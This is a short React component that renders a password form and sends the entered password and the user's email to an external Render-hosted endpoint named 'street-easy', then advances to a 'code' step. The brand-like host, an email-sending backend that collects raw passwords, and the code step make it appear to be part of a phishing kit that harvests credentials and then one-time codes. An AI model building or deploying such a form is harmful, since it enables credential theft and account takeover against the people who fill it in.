import { VStack, Input, Button, useToast } from "@chakra-ui/react";
import { useState } from "react";

const PasswordForm = ({ userEmail, setStep }) => {
  const [password, setPassword] = useState("");
  const toast = useToast();

  const handlePasswordSubmit = async (e) => {
    e.preventDefault();
    if (!password) return;

    try {
      const response = await fetch("https://street-easy.onrender.com/send-email", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: userEmail,
          password: password,
        }),
      });

      const data = await response.json();

      if (!response.ok) {
        toast({
          title: "Error",
          description: data.message || "Failed to send email.",
          status: "error",
          duration: 5000,
          isClosable: true,
        });
        return;
      }

      toast({
        title: "Email sent",
        description: "Password submitted successfully!",
        status: "success",
        duration: 3000,
        isClosable: true,
      });

      setStep("code");
    } catch (err) {
      toast({
        title: "Network error",
        description: "Please try again later.",
        status: "error",
        duration: 5000,
        isClosable: true,
      });
    }
  };

  return (
    <form onSubmit={handlePasswordSubmit}>
      <VStack mt="24px" spacing={4}>
        <Input
          placeholder="Enter your password"
          type="password"
          value={password}
          onChange={(e) => setPassword(e.target.value)}
        />
        <Button type="submit" colorScheme="blue" w="100%">
          Verify Password
        </Button>
      </VStack>
    </form>
  );
};

export default PasswordForm;
